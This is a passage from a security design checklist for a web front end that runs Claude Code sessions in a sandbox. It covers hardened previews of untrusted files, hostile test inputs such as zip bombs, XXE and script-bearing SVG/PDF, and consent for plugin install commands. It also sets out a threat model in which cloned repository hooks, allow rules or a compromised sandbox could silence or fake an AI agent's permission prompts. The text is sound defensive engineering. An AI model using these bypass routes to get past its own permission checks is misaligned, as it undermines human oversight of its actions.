    expands no DTD entities, internal or external: a "billion laughs" or an XXE entity is an error, nothing is fetched
    or grown. mammoth writes HTML; in the worker, htmlparser2 12.0.0 tokenizes it and an allowlist keeps headings,
    paragraphs, lists, tables (colspan/rowspan 1–100), quotes, code, line breaks, rules, bold/italic/underline/strike/
    sub/superscript, links, pictures and ids — script, style, frames, objects, forms, SVG and MathML go with all they
    hold, every other element is unwrapped, every other attribute dropped, at most 200,000 nodes, 60 levels and 16
    million characters. The page draws that tree with Preact (elements and attributes checked again against the same
    lists). Links: `http(s)` and `mailto:` in a new tab (`noopener noreferrer`), `#bookmark` a jump inside the
    document, anything else (`javascript:`, `data:`, `file:` …) text. Pictures: only those inside the file (mammoth's
    external file access stays off: a linked picture is never fetched), kept only when their bytes are an image the
    browser shows (EMF, WMF, TIFF, an HTML file named `.png`: a note), within 200 pictures, 40 MB and 150 million
    pixels, as `blob:` images revoked once decoded.
  - *Excel (`.xlsx`, `.xlsm`)*: SheetJS Community Edition 0.20.3 in the page's sheet worker, from the
    tarball SheetJS publishes on its own CDN, vendored (`code/web/vendor/xlsx-0.20.3.tgz`) and pinned by its SHA-512
    in `package-lock.json` (a unit test checks the file against the lockfile; npm's `xlsx` stops at 0.18.5, which has
    a prototype-pollution and a ReDoS advisory, so the registry is never used). SheetJS unpacks a zip itself, all of
    it, with an inflater that trusts the sizes a file declares (a part that declares 0 bytes grows without bound): it
    never sees the file's zip. The reader above unpacks it within its caps, only the parts values live in are kept
    (the content types, the package's and the workbook's relationships, the workbook, the sheets, shared strings and
    styles; pictures, embedded objects, comments, printer settings and macros dropped; at most 48 MB of them: SheetJS
    peaks near 800 MB there, measured) and they are packed again, uncompressed, into a zip of the page's own making.
    SheetJS also builds objects in proportion to ranges a sheet declares — a `<hyperlink ref="A1:XFD1048576">` made a
    stub cell for each of 17 billion cells (its `sheetRows` does not apply there), a `<col>` an object per column it
    spans — so each sheet part is rebuilt as its root element and its `<sheetData>` alone (the values): no hyperlinks,
    merged ranges, column definitions, dimension, validations or conditional formats reach it. Only that zip reaches
    SheetJS — never its compound-file, HTML, CSV, SYLK or other readers. Options: formulas not read
    (`cellFormula: false`) — the values shown are those the file saved, nothing is computed — no HTML, styles, macros or
    external links; at most 100 sheets, 1,000,000 rows and 200 columns a sheet, 2,000,000 cells — counted as each
    row's width, empty cells included (one value in column 200 of a million rows would be 200 million slots) — and 40
    million characters in all (a string shared by a million cells counts each time), 2,000 characters a cell. Cells are text
    in the same virtual table as CSV files. (Formula injection is not a concern: nothing is exported or computed.)
  - *OpenDocument spreadsheets (`.ods`)*: the page's own reader (`office/ods.ts`: `content.xml` through the zip
    reader, htmlparser2 in XML mode, no tree built). SheetJS copied a repeated cell for every repetition
    (`table:number-rows-repeated` × `table:number-columns-repeated`: one value repeated 16,384 columns and a million
    rows was 17 billion cells); here a repetition costs nothing until it has a value to show, and then counts against
    the same caps. Each cell's text as the file saved it (what the application displayed), never a formula.
  - *PowerPoint (`.pptx`)*: the page's own reader in the deck worker (the zip reader above, htmlparser2 in XML mode —
    a tokenizer: no DTD, no entities beyond XML's five) gives an outline: each slide's title, its text by paragraph
    and level, tables as rows of text, pictures (as for Word) and speaker notes. No layout, themes, charts or
    animations; no renderer that draws slides as they look is both small and free of HTML strings.
  - *Notebooks (`.ipynb`)*: parsed in the data worker (`JSON.parse`: `__proto__` is a key, never a prototype; every
    field read only when it is the notebook's own and of the expected type; at most 5,000 cells, 200 outputs a cell,
    1 MB an output, 20 MB in all, 500 images and 200 million pixels; the page draws 100 cells at a time, more on
    request, and at most 2,000 formulas and 50 diagrams in the whole notebook — the rest stay text). Markdown cells
    with the page's Markdown renderer; code highlighted with CodeMirror's parsers as text; streams and tracebacks as text with their ANSI colours (a one-pass parser: SGR
    colours become classes or CSSOM colours, every other escape sequence — cursor moves, OSC titles and links — is
    dropped); PNG, JPEG and GIF outputs from their base64, kept only when their bytes are that image; SVG outputs only
    as `<img>`; `text/latex` with KaTeX. `text/html` and `application/javascript` outputs never touch the page: a
    button shows them in the artifact viewer. Widgets, Plotly, Vega and the like need a live kernel: their text.
  - *Formulas*: `$…$` and `$$…$$` in Markdown previews and notebooks (not in the chat), found by a one-pass scanner
    (money such as "$5 and $10", code spans and fences stay text; linear on crafted input, timed by the unit tests)
    and drawn by KaTeX 0.19.0 **in the page's math worker**, never on its main thread: KaTeX's macro limit counts
    expansions, not what they produce (a `\def` of 1,000 characters used a few thousand times took minutes), so a
    formula that defines macros (`\def`, `\gdef`, `\edef`, `\xdef`, `\let`, `\futurelet`, `\newcommand` and its
    relatives, `\DeclareMathOperator`) is shown as its source, at most 200 expansions are allowed, one formula is sent
    to the worker at a time, and a formula that takes longer than 3 s ends the worker (it shows as source; the next
    one starts a fresh worker). KaTeX renders to an HTML string there (output `html`, `trust` off: `\href`, `\url`,
    `\includegraphics`, `\html…` do nothing; `maxSize` 20 em; 10,000 characters a formula), htmlparser2 turns it into
    a tree of span/svg/path/line, classes, the SVG attributes KaTeX uses (numbers and path data) and style properties
    from a short list with plain values (no `url(`, `var(` or `expression`), at most 20,000 elements; the page draws
    that tree with Preact, styles through the CSSOM (`position` only `relative` or `absolute`: inside the formula's
    box, never `fixed`). Each of KaTeX's boxes (`.katex-base`) clips what it paints (`contain: paint`): a negative `\kern`,
    `\hspace` or `\raisebox` — which `maxSize` does not limit — cannot move a formula's text over the words around it
    (a browser check hit-tests where such text would land). Formulas are drawn only as they come near the view. KaTeX's
    stylesheet and fonts are the build's copy (`style-src`/`font-src 'self'`), loaded with the first formula.
  - *Phones and small tablets*: a mobile browser often ends a tab well below 1 GB (and a reload loses unsaved edits),
    so a small device — `navigator.deviceMemory` of 4 GB or less where the browser tells it (Chromium); else (Safari,
    Firefox) a touch screen (`pointer: coarse`) whose shorter side is under 768 CSS pixels — gets smaller caps
    (`src/preview/device.ts`, `limits.ts` `SMALL`): a Word part 1.5 MB, a workbook's sheets 8 MB (and 500,000 cells),
    a slide 4 MB, a notebook 5 MB, a PDF 10 MB, one picture 25 million pixels and a document's, deck's, notebook's or
    Markdown file's pictures 50 million in all, half the bytes of pictures, Office parts 64–80 MB in all. Measured
    under a 256 MB heap (`test/memory.test.ts` runs every reader just under these caps in a child Node process with
    `--max-old-space-size=256`), the whole process peaks near 175 MB (Word), 205 MB (sheets), 170 MB (a slide) and
    75 MB (a notebook), Node's own ~36 MB included. Over one of them the preview says it is limited on this device,
    with the size and the limit, and offers Download (a browser check on a phone with 2 GB); the page tells the worker
    which caps to use with each job.
  The browser checks preview every format with zero CSP violations on the page and open hostile files (an SVG with a script, an
  `onload` handler and external references; a PDF with JavaScript in its open action, page and link actions, a
  launch action, `javascript:`/`file:` links and a form submit; a PNG claiming 50,000 × 50,000 pixels; a line of
  300,000 commas; a billion-laughs YAML; JSON 5,000 levels deep; `__proto__` keys; a Word file with markup in its
  text, `javascript:`/`data:`/`file:` links, a linked picture, an HTML ".png", an SVG with a script and an EMF; a
  Word part with a billion-laughs DTD and external entities; zip bombs — a 100 MB part, a part that lies about its
  size, a workbook claiming every column and a million rows, one 2,000-character string in 30,000 cells; a deck with
  markup and an external picture; a notebook whose outputs try the network, top navigation and popups; HTML that
  tries everything; a diagram whose directive tries to loosen Mermaid): nothing runs on the page, nothing is fetched
  from outside, no dialog, no popup. *Remaining*: Firefox and older Safari do not enforce Trusted Types (the rest of
  the policy still applies; DOM-only rendering is the defence, Trusted Types the backstop), and pdf.js is a large
  parser of untrusted input running on the code origin — a pdf.js bug that ran script in its worker would act with
  the page's cookies; moving PDFs to the sandboxed origin is the option if that ever matters.
- [x] **Answers to Claude's questions are answers, for that question only.** When Claude asks you something (its
  AskUserQuestion tool) the page's form sends `{decision: "answer", answers}`; the code container accepts it only for
  a waiting AskUserQuestion prompt and only answers to that prompt's own questions (one line each, ≤ 2,000
  characters, no control characters), and hands Claude Code the tool's input with those answers — the SDK's own
  channel. Any other tool's prompt can only be allowed or denied.
- [x] **Plugins: a marketplace's install command runs only with your yes, for that command's hash.** Plugins and
  marketplaces are managed with `claude plugin …` in the sandbox, in the spawn server's fixed shapes (a plugin or
  marketplace name; a marketplace source `owner/repo`, an `https://` URL or a folder of the workspace, resolved in the
  sandbox; `--scope` user/project/local; never `-y`, `--prune` or `--config`). Some marketplaces install a plugin by
  running a command they declare (or fetch it with a "headers helper" command). Claude Code then refuses to run it
  until someone accepts it; with `--json` it reports the command and a SHA-256 over it and the catalog's revision.
  The page shows that command **verbatim** (as text, with invisible direction and control characters made visible)
  and its SHA-256, and only **Run this command and install** sends the same request again with
  `--accept-command=<that sha256>` — which the CLI honours for exactly that command, plugin and catalog revision (a
  changed catalog makes it ask again). The command runs in the sandbox, with the sandbox's files and network; the
  confirmation is about consent to a third party's command, not a new boundary. (`claude plugin` ignores
  `--accept-command` inside a Claude Code session; the spawn server runs these listings outside one — a person
  accepted it in the page.) After a change the open sessions reload their plugins.
- [x] **MCP servers of your own run in the sandbox.** The page adds or removes user-scope servers in the sandbox's
  Claude Code configuration (`claude mcp add-json … --scope user`, `claude mcp remove … --scope user`) in one checked
  shape: stdio `{command, args, env}` or http/sse `{url, headers}`, one-line values, never the stack's
  `bedrock-shared`. A stdio server's command runs **inside the sandbox only** — like everything Claude Code starts —
  never on your computer, and the page says so. Reconnecting a server or switching it off/on applies to one session
  (the SDK's own controls). The status the page shows never includes a server's environment or headers, and an
  address is shown without credentials or query.
- [x] **A fresh password, its own unlock, its own Origin.** The code host (`code.PORTAL_HOST`) needs the session and
  an unlock typed on that host (`bn_code`, remote `__Host-bn_code`: host-only, `HttpOnly`, `SameSite=Strict`, 12
  hours, signed with a salt of its own — the terminal's unlock never opens the Code page; the Code page's opens the
  terminal only through the single-use hand-off below; voided by Sign out and by a new password). Caddy asks
  `/auth/verify?app=code`, fixed in the Caddyfile. A WebSocket and every request that changes something must carry the
  code host's own `Origin` — checked by the web app and again by the code container; client copies of the headers only
  Caddy may set are deleted first.
- [x] **One unlock for the page and its terminal panel, handed over once.** The panel (and "open in a new tab")
  starts at `/.bn/terminal` on the code host, which Caddy sends to the web app after the code host's check; the web app
  checks the session, the Code page's unlock and the request's fetch metadata: `Sec-Fetch-Site: same-origin` (the
  Code page itself), or `none` together with `Sec-Fetch-Mode: navigate`, `Sec-Fetch-Dest: document` and
  `Sec-Fetch-User: ?1` — the address typed, or opened from a bookmark or the history, which browsers send only for a
  navigation the person started. A link opened from another app (mail, chat, a PDF reader) counts as typed: it
  opens your terminal page or its *Open … here?* question, never a launch (that needs the panel's own launch token).
  A link on another website gets the sign-in (the session cookie is `SameSite=Strict`) or, from another of the
  web app's hosts (`same-site`), the card; `cross-site`, `same-site` and a request without the headers are refused. A
  refused one gets a card (403: "Open the terminal from the Code page", a button to the Code page), never the
  hand-off. Safari may not send `Sec-Fetch-User`, so a typed address there can show the card: that fails closed and
  only costs convenience. Then it redirects to the terminal host's `/.bn/unlock-callback` with a token: signed with a salt
  of its own, for exactly this site's terminal host, valid 60 seconds, single-use (its nonce is remembered), void
  after a web app restart or a new password, carrying the Code page unlock's time and the Tailscale login. Caddy
  sends that path to the web app before the terminal host's check; the web app redeems the token there and sets the
  terminal's own unlock cookie (host-only, `HttpOnly`, `SameSite=Strict`) **with the Code page unlock's time** — so
  it ends when that one does (12 hours after the password was typed; Sign out and a new password end both) and is
  not a fresh 12 hours. Both redirects send no `Referer` and are never cached. The unlock goes one way only: the
  terminal's never opens the Code page. Remotely, the terminal host gets its own session cookie with the token (as
  the session hand-off does), only while `REMOTE_TERMINAL` is on, and only for the same Tailscale login.
- [x] **Remote: with the terminal's switch.** The remote sites route the code host only while `REMOTE_TERMINAL` is
  on (one switch for "the sandbox from outside"): `lib/code.sh` writes `REMOTE_CODE_HOST` (`<base>-code.<tailnet>`,
  a sixth Tailscale Service, or `code.<your domain>`); otherwise the remote blocks match nothing and the web app
  refuses it.
- [x] **Orphans and resumes.** A killed spawn server leaves its Claude Code processes running (reparented to the
  container's init): they finish what was already approved, but nothing new can be approved. The spawn server
  records its children and, when it starts again, ends the ones still running Claude Code's stream-json mode; the
  code container never opens a second process on a session it has open (opening it again returns the open one).
- [x] **Turned on only where it is local.** In Settings, `CODE_ENABLED` is *widen-local*: turning the Code page on (it
  adds a host for Claude Code processes with the sandbox's internet access, reachable from the browser) works only
  from the computer running DevOS ADE. With the browser terminal off it turns the terminal on too, with the
  terminal's folder (`TERMINAL_WORKSPACE`, or the default `~/devos-ade-workspace` — `~/bedrock-now-workspace` on an
  install that already has it), which Settings names before you
  confirm and `./stack` checks first by the same rules as `./stack terminal enable` (never your home folder, a system
  folder or this DevOS ADE folder); another folder is chosen in a terminal (`./stack code enable --workspace DIR`).
  Turning it off — the safer direction — works from anywhere the settings can be changed. The update helper runs
  `./stack code enable` or `disable`; neither restarts the terminal container (its tmux session goes on). A change
  that fails is rolled back, and a terminal it had turned on is turned off again (the failure says so, or says how to
  do it when that fails too). `CODE_ALLOW_BYPASS` (*Bypass permissions* above) is *widen-local* the same way; a
  change recreates the code container only. `CODE_AUTO_MODE` and `TERMINAL_AUTO_MODE` (*Auto mode* below) are
  *widen-local* too; a change that picks other managed settings for the sandbox recreates the terminal container (its
  shells end) and, for the Code page's, the code container is recreated too.

**What a compromised sandbox gains** (beyond what it has as the terminal): it can show arbitrary *text* in the Code
page — fake tool output, fake diffs, misleading permission sentences, wrong session titles, a fake plugin catalog
or MCP status — deny service (kill the
spawn server: restarted in 2 s; flood: capped; hang: timeouts), and write permission through *Always* (only for itself; into your folder's settings only through the explicit workspace button). A file
it writes can be previewed, which shows its content and runs none of it on DevOS ADE's pages (an HTML file's or a
notebook output's script runs only in the sandboxed artifact viewer: another site, no network, no cookies). It
cannot run script in your browser, reach the code container over the network, read its files, make it open or
follow a path, call host callbacks other than `canUseTool`, obtain `CODE_PROXY_SECRET`, the master key or the unlock
cookie, change the prices or costs shown, answer a permission prompt, or accept a plugin's install command (the hash
goes back only after your click, and a confirmation whose hash is not a SHA-256 is never offered). *Project
settings*: sessions load `/workspace/.claude` settings (hooks included) like the terminal does once you trust the
folder; they run in the sandbox either way.

**What a compromised code container gains** (a bug in the SDK, `ws` or the page): it can drive the sandbox (as
above) and serve script on the code origin — the same standing as the other app hosts: the cookies it could
target are `HttpOnly`, the web app checks the Origin of every change, and only the web app may frame it. Pinning the
page's script hashes in Caddy's CSP would take even that away (an open question).

### Projects

A project is a record of the Code page: a name and a folder of the workspace (the **Workspace**, `/workspace` itself,
is always there and has no record). The records are kept by the code container in its volume
(`<project>_code-state`, `projects/projects.json`: mode 600 in a folder of mode 700), never in the workspace or the
sandbox. At most 64; a folder is 1 to 4 names, none starting with `.`, at most 160 bytes, no control or
direction-changing character; a record that does not fit (a file someone changed) is dropped, never trusted.

The Terminal page's Projects panel lists them too (JON-1158). The web app cannot reach the code container (no shared network),
and `code-state` holds Git tokens and keys, so the code container writes a one-way summary into a volume of its own
(`<project>_code-projects-public`, `projects-summary.json`: mode 644, written whole by a rename; read-write in `code`,
read-only in `portal` at `/data/code-projects`). It holds only `id`, `name`, `root`, `path`, `host`, `mode`, `gone`, `folder`
and `kept` of each project: no token, key, remote or setting. The web app treats it as untrusted (`settings.code_projects`:
at most 64 rows, the id `ws` or `p_` and 8 hex, a one-line name of at most 80 characters, a path that is the workspace, a folder
of it as `folder_ok` takes it, or a folder of this computer outside the workspace; a row that does not fit is dropped; a
missing, old or corrupt file means no list, and the panel says so).

The model you picked last for new sessions is kept beside them (`prefs/prefs.json`, the same modes: `GET` / `PUT
/api/prefs`, the page's own Origin for a change), so every browser and device of your sign-in starts alike: model ids
only (never one of Claude Code's aliases, at most 128 characters), anything else refused (400) or read as no choice.

- [x] **A project is not a boundary.** Every project is in the one sandbox: the same user, the same workspace, the
  same key and budget. A session started in one folder can read and change every other (Claude Code's working folder
  is where it starts, not a limit; `--add-dir` stays refused). Projects organise your work; they do not isolate it.
- [x] **The terminal's `project` command can add a project, and that is the one thing the sandbox may start (JON-1059).** `project add`
  and `project new` (terminal/bin/project) ask the code container through `/tmp/bn-project/link.sock`, which bn-coded keeps (op
  `project.link`) on the one connection the code container holds open to it — no new port, and nothing in the sandbox is reachable from
  outside. bn-coded checks the shape (a real folder under the workspace, never through a link, none starting with ".", a name and a
  repository name of plain characters; at most 20 requests a minute) and the code container checks it again with the rules above (at most
  64 projects, one project per folder) and adds the record: a name and a folder, the same record the page makes. It changes no trust: a
  folder's own Claude Code settings still apply only once you trusted them, and a project is not a boundary anyway (above). What it
  adds is that code in the sandbox can put entries in the project list (up to the limit); the Projects tab shows them and *Remove* takes
  them off. `project add --keep` (a private repository on the built-in git server, the remote added, pushed) is done only while *Let
  Claude use this host* is on for the Local git server — the same switch as the sandbox's git, since it is the same authority — and
  otherwise adds the project and says what to turn on. The code container also adds projects by itself
  (`autoproj.mjs`): bn-coded's `git.repos` with `files: true` lists the repositories (two levels down, no link followed, no git run, at most 50)
  and the workspace's direct folders that hold a common project file (`package.json`, `pyproject.toml`, `go.mod` …, at most 50; `lstat`, so a link
  is no mark), and each that is not a project, inside or around one, or in the removed list becomes a project through the page's ordinary add of a
  folder — when the project list is asked for and every 45 s while a page is connected, one look at a time, at most 10 added per look. *Remove from
  Code* is remembered by folder (`removed` in the project records, at most 200; the first version's `found` list is read as removed). A repository
  with no remote of its own is also kept (keep.mjs) while the server is connected and *Let Claude use this host* is on for it — the same
  authority as `project add --keep`, read from the host's switch, never assumed; a failure is logged once. Nothing changes a project's trust.
- [x] **The page names a project by its id, never by a folder.** Every call that works in a project takes
  `?project=<id>` (`ws`, or `p_` and 8 hex digits). The code container looks the id up in its own records and sends
  bn-coded that record's folder as the op's root (`root: /workspace/<folder>`); a malformed id is refused (400), one
  the records do not have too (404). A `?project=` link only picks a project of the list (an unknown id is said); it
  never creates one. Calls for the Workspace send no root at all: the same ops as before projects.
- [x] **Every path stays in the workspace, whatever the root.** bn-coded takes a root only when it is a real folder
  (not a link) under `/workspace`, at most 8 levels down and not a trash folder. A relative path resolves against the
  root and may not leave it by `..`; an absolute `/workspace/…` path is allowed (the page uses one for a file of
  another project). The result, resolved by the sandbox's `realpath`, must be in `/workspace`: a link from one
  project into another is followed (the sandbox can go there anyway), a link out of the workspace is refused, as are
  NUL bytes and names over the limits. `/workspace`, a root itself and a trash folder are never deleted or renamed;
  a delete in a project goes to its folder's `.devos-ade-trash/`. git runs with the root as its repository (its
  parent as `GIT_CEILING_DIRECTORIES`): a repository above the project is not used. Run & test, launch.json and the
  Permissions view read the root's files. Tests: `code/test/bn-coded-projects.test.mjs`.
- [x] **The watchlist of a session in a project covers both folders**: the workspace's own top folder (its `.git`,
  hooks, `.envrc`, `.vscode`, `.claude` … — what runs when you open the workspace on your computer) and the project's
  folder, whose files the cards name as paths of the workspace (`app/.envrc`); Revert puts each back in its own
  folder. Other projects' folders are checked by their own sessions' turns, not this one's.
- [x] **A project's own Claude Code configuration applies only once you trusted it, as it is.** Claude Code started
  by the SDK applies what it finds with no trust step (the terminal's `claude` asks whether to trust a folder first).
  Every session runs it with `--project-config-root=<its folder>` (Claude Code 2.1.296 has the flag; bn-coded starts no
  Claude Code without it, exactly once, as the folder the process runs in, real paths compared — it only narrows; in
  the Workspace it only turns off the discovery of `.claude/` folders below, its own applying as before). Then it
  reads the folder's `.claude/` — `settings.json` and `settings.local.json`, and the commands, agents, output styles,
  skills, workflows and routines whose front matter can grant tools (`allowed-tools`), declare hooks or MCP servers —
  and its `.mcp.json`; from every folder above it up to the git root (the first with a `.git` that holds a `HEAD`;
  outside a repository, up to but not including `/workspace` itself) those six `.claude/` trees as well — a monorepo's
  skill counts for a package inside it;
  and nothing from `.claude/` folders below it (the flag turns that discovery off). A cloned repository's
  `SessionStart` hook would run, its allow rules or a skill's `allowed-tools` would silence the permission cards, its
  `env` would change what runs, its MCP servers would start. So a process in a project's folder starts with your own
  settings only (`settingSources: user` — the sandbox's `~/.claude`; the project's `CLAUDE.md`, skills, commands and
  agents are not read either) and, of MCP servers, only the stack's own (`--strict-mcp-config`), and the session says
  so, until you trusted that configuration exactly as it is: the project's ⋯ › *Claude Code settings…* (also shown
  before a new session there) lists what the settings files set — hooks with their commands, allow/ask/deny rules,
  the default mode, extra folders, environment variables, programs they name (`apiKeyHelper` …), MCP servers with
  everything they say, and every other key — and every other file, the folders' above it too, with the front matter
  keys that grant something (`allowed-tools`, `tools`, `hooks`, `mcpServers`, `permissionMode`, `model`,
  `disallowed-tools`); the project's record keeps the hash of all of it. Changed since — a pull that adds an agent,
  here or in the monorepo above: not applied until you look again. A folder with nothing of it (no file in those
  places, no `.mcp.json`) needs nothing (its `CLAUDE.md` is read: instructions, it grants nothing). Trusting works
  from anywhere the page does (like answering a permission card: it runs things in the sandbox, not on your
  computer). The Workspace's own `.claude/` applies to the Workspace by policy, as before projects; it is yours, not a
  project's, so a project outside any repository does not list it (it applies there as it does everywhere).
  The other tools' files of a project (Codex's, Copilot's, Cursor's, Grok's …: [Your AI
  subscriptions](#your-ai-subscriptions)) are listed in the same dialog as a part of their own, with a hash of their
  own: they change nothing for Claude Code on Bedrock or on your plan, which decide on Claude Code's part alone — the
  listing v0.23.0 made.
  - *What you were shown, and what not.* The code container recomputes the hash from the texts it read (each text's
    own SHA-256 checked against the sandbox's; the list itself checked: the project's `.claude/` and `.mcp.json`, and
    paths under a `.claude` above it, sorted, once each). bn-coded reads at most 500 files, 2 MiB in all, 256 KiB each,
    12 folders deep, names in any case — compared compatibility-normalized and case-folded in full, as a disk that
    folds names opens them (a macOS workspace reads `.Claude` as `.claude`, and `.claude/ſettings.json` as
    `.claude/settings.json`), from each folder's own entries, never by looking a spelling up; a folder that can be
    entered but not listed makes it unverifiable (what it holds is not known). Beyond that, a linked git
    worktree or a submodule (a `.git` that is a file, here or above: Claude Code reads another checkout's
    configuration then), or a file that cannot be read whole as text — a link out of the workspace, a link to a
    folder, a FIFO, a `.claude` that is a link — and it is *unverifiable*, never trusted. Front matter — of every text
    file there, whatever its name — is found where Claude Code finds it (2.1.296's own reading, mirrored: one BOM off,
    `---`, any whitespace JavaScript's `\s` knows up to a line feed — a form feed, an NBSP, U+2028, blank lines … —,
    the block up to its first `---`, wherever that is) and read strictly: only top-level `key: value` lines and `- item`
    lists, a grant key's value a plain scalar (its key in any case). A grant found in Claude Code's block or in this
    page's plain one is listed; anything off — a text that starts with `---` where the two do not read the same block
    (another opener, a `---` inside a value, a closer not on a line of its own, no closing `---`), a CR alone, another
    control character or a NEL, U+2028 or U+2029 in the block (YAML readers take each as a line break: a key after one
    in a `#` comment is read), more than one BOM before it, a block over 64 KiB, or anything a YAML parser could read differently (flow style, quotes, anchors and aliases, tags,
    explicit keys, block scalars, a key twice) — leaves the summary incomplete, never trusted. The shell commands a
    skill or command runs each time it is used (``!`…` `` after whitespace and ```` ```! ```` blocks, read as Claude
    Code reads them — in the body after the front matter, as Claude Code does, and in the whole text —, inline code
    first blanked; and read a second way, a span right after `!` not taken as code: the union listed) are listed with the file's grants, each whole: a file with more than 200 of them, or one longer than
    2,000 characters, leaves the summary incomplete. A trust is recorded with the epoch of the reading it was made under (`TRUST_EPOCH`):
    one recorded before the current reading (v0.21.1's could miss front matter Claude Code reads; before v0.24.0 the
    other tools' files were not all listed) is not applied until you look at the settings again (*recheck*; said once
    per project and reading) — but one of v0.23.0's whose hash is Claude Code's part as it is now (no plugin turned
    on), and whose summary is complete under today's reading, is carried over for Claude Code: recorded anew, its time
    kept, the other tools' part not trusted with it (an agent's first start there asks for it). The settings files and `.mcp.json` are summarised whole or not at all: more
    than 200 entries in a section, a value over 2,000 characters or invalid JSON leave no hash to trust. Plugins bring
    folders of their own (hooks, MCP and language servers) that are not listed. Of Claude Code's own keys (2.1.309
    reads them at the top level of `.claude/settings*.json`; matched here after parsing, in any case, so a `\u`-escaped
    spelling is the same key): `extraKnownMarketplaces` (and its alias `additionalMarketplaces`) adds a marketplace —
    code nobody here has looked at — and is never trusted; each plugin `enabledPlugins` turns on is listed when it is
    installed in the sandbox already (Claude Code's own record, `~/.claude/plugins/installed_plugins.json`, for every
    user or for that folder), its version and commit in the hash, so an update there is looked at again; one that is
    not installed (Claude Code could fetch it), or a record that cannot be read, is never trusted. Claude on your plan
    has a record of its own (claude-sub's folder): the trust keeps a second hash, of the same files with the plugins
    as installed there, and a session on your plan applies the settings only while that one holds — a plugin it has
    not installed (or its record unreadable): it starts with your own settings only, and says so. *Trust* confirms
    what the dialog showed of both records: either one changed between the dialog and the click is a conflict, and
    nothing is stored. Of the other keys,
    `pluginConfigs` (the options of plugins already on) and `strictKnownMarketplaces` / `allowedMarketplaces` (read
    from managed settings only, and they only narrow) are shown as they are; those that bring plugins or a place to
    fetch them from, by their exact names (`plugins`, `pluginDirs`, `pluginDirectories`, `additionalPlugins`,
    `syncClaudeAiPlugins`, `prependPlugins`, `appendPlugins`, `pluginSuggestionMarketplaces`), and an `env` variable of
    Claude Code's about plugins (`CLAUDE…PLUGIN…`: a seed or cache folder) make the settings untrustable; any other key
    is shown under Other settings, as every key is. `.mcp.json` is not read for plugins (its server names are names). A
    `.claude/settings*.json` in a folder above the project is Grok's and Copilot's (Claude Code does not read it there):
    it is in the other tools' part, under the broader rule below. Another tool's file is its own
    configuration, read more broadly: a JSON or JSONC file is parsed and a key that is one of the tools' own plugin or
    marketplace keys (`plugins`, `marketplaces`, `enabledPlugins`, `extraKnownMarketplaces`, `additionalPlugins`,
    `pluginDirs` …: their exact names, in any case, `-` and `_` aside — never a word that only holds one, as a
    dependency named `eslint-plugin-react` does), at any depth, makes it untrustable, as does one that does not parse —
    or a line break JSON and JSONC readers do not agree on (a CR alone, U+2028, U+2029) or a comment left open; there is
    no TOML or YAML parser here, so such a file's words are looked at whole (each pattern linear in the text) and one
    with a backslash (an escape or a folded line), or in YAML a complex key, a merge, an alias or a tag (after any line
    break YAML knows, NEL, U+2028 and U+2029 too), is untrustable too; a `marketplace.json` counts by its name; a file
    not shown whole is not looked into (it is incomplete already). Each hook and
    MCP server is shown whole (its entry as JSON with sorted keys, beside a friendly line; one naming more than one of
    a command, a URL and a prompt is marked); every character but printable ASCII, a tab or a line break is shown as
    `⟨U+…⟩` (line breaks, tabs and runs of spaces as ⏎, →, ·), and a value with such a character, a long run of
    whitespace (or much of it) or many lines must be opened in full before *Trust* is offered — one rule, written in
    the backend and the page alike (a test compares them). Not shown in the dialog: the rest of a skill, command or
    agent file (instructions for Claude — the dialog says to read them in the explorer), and the scripts and packages
    a trusted hook or MCP server runs (`bash scripts/x.sh`, `npx some-package`): those are not covered by the hash
    either, and the dialog says so. A session's start (and each prompt of a running one) compares the hash alone —
    bn-coded hashes the same files, no texts sent; the texts are read for the dialog and for *Trust*.
  - *Every start decides, and fails closed.* A decision is made for each process start — a new session, a resume, a
    prompt that restarts one, a switch to *Bypass permissions*, a file restore, *Allow once*, a new conversation Claude
    Code started — and taken by that start only; a start without one gets your own settings only. A decision that
    changed (you trusted it, stopped trusting it, or it changed) restarts the session's process at its next prompt.
  - *What was checked is what applies — as far as a check can tell.* Claude Code reads the files itself after the
    check. A process started with the folder's configuration applied (trusted, or none there) is checked again once
    Claude Code has read it (its initialization): changed in between — files added too —, it is closed at once and
    the next start does not apply them. Hooks that ran in that moment (a `SessionStart` hook) ran: only something
    already running in the sandbox can change the files that fast, and that can write your own settings
    (`~/.claude/settings.json`, always applied) just as well — the sandbox is one trust domain. Passing the checked
    configuration to Claude Code instead of letting it read it would need bn-coded to accept `--settings` and an MCP
    configuration from the code container, which it refuses on purpose.
  - *The Workspace keeps applying its own*, as before projects: it is the folder you chose for the sandbox, and
    turning its configuration off would change existing installs silently. *Open in the terminal* runs the
    terminal's `claude`, which asks its own folder-trust question.
  - *What the flag changes for you.* Every Code page session, the Workspace's too, runs with `--project-config-root`
    (its own folder), so Claude Code's discovery of `.claude/skills` folders below the session's folder is off
    everywhere: skills there are not picked up (put them in the project's own `.claude/skills`). And Claude Code
    refuses `claude mcp add --scope project` in such a session ("Project-scope MCP server changes are unavailable…"):
    add an MCP server in the page's MCP panel or with user scope.
- [x] **Sessions are placed by their folder, checked twice.** Claude Code keeps a conversation in
  `~/.claude/projects/<its folder, every character but letters and digits as ->/`, a lossy name (`/workspace/a-b` and
  `/workspace/a/b` share one). bn-coded reads only the `-workspace` and `-workspace-*` store folders (real folders,
  not links) and takes a transcript's own working folder only when it is a folder of `/workspace` (no `.` or `..`)
  whose name encodes back to that store folder; anything else is skipped. The code container checks it again, keeps
  it by session id and resumes the session there (the transcript must be in that folder's store); the page drops a
  row with any other folder. A session's project is the one you added it to (*Add to project*: a label by id in the
  same file), else the deepest project whose folder holds its folder, else the Workspace. Nothing the sandbox says
  creates a project or moves a session into one.
- [x] **New project and Remove from Code.** *An empty folder*: bn-coded makes it (its parent a real folder, the name
  not there yet) and, ticked, runs `git init` with no template (no hooks) and the Git panel's neutral configuration.
  *A folder in the workspace*: the folders `project.check` reports as real folders (at most 64 asked at once; a link
  is never offered). *Clone*: the Git panel's clone ([below](#git-remotes-and-git-hosts)), then the record. *Remove
  from Code* removes the record and its labels only. The folder moves to the workspace trash only when you tick it and
  type its name again, and not while a session runs in it — also one whose folder leads there through a link, by the
  sandbox's realpaths (409). The folder itself is moved (`project.trash`), only when it and every folder above it are
  real folders: a project folder that has become a link is refused, never followed.
- [x] **Open a terminal here** asks bn-coded for a new window of the terminal's tmux session in the root
  (`terminal.window`, the root checked as above); nothing is typed into it.
- [x] **The page checks what it is sent.** Records and sessions from the backend are checked again (ids, folders,
  names of one line without control or direction-changing characters, shown as text); the folder the page shows is
  made from the record's folder, never taken from the backend's text. The browser checks against a mock run a hostile
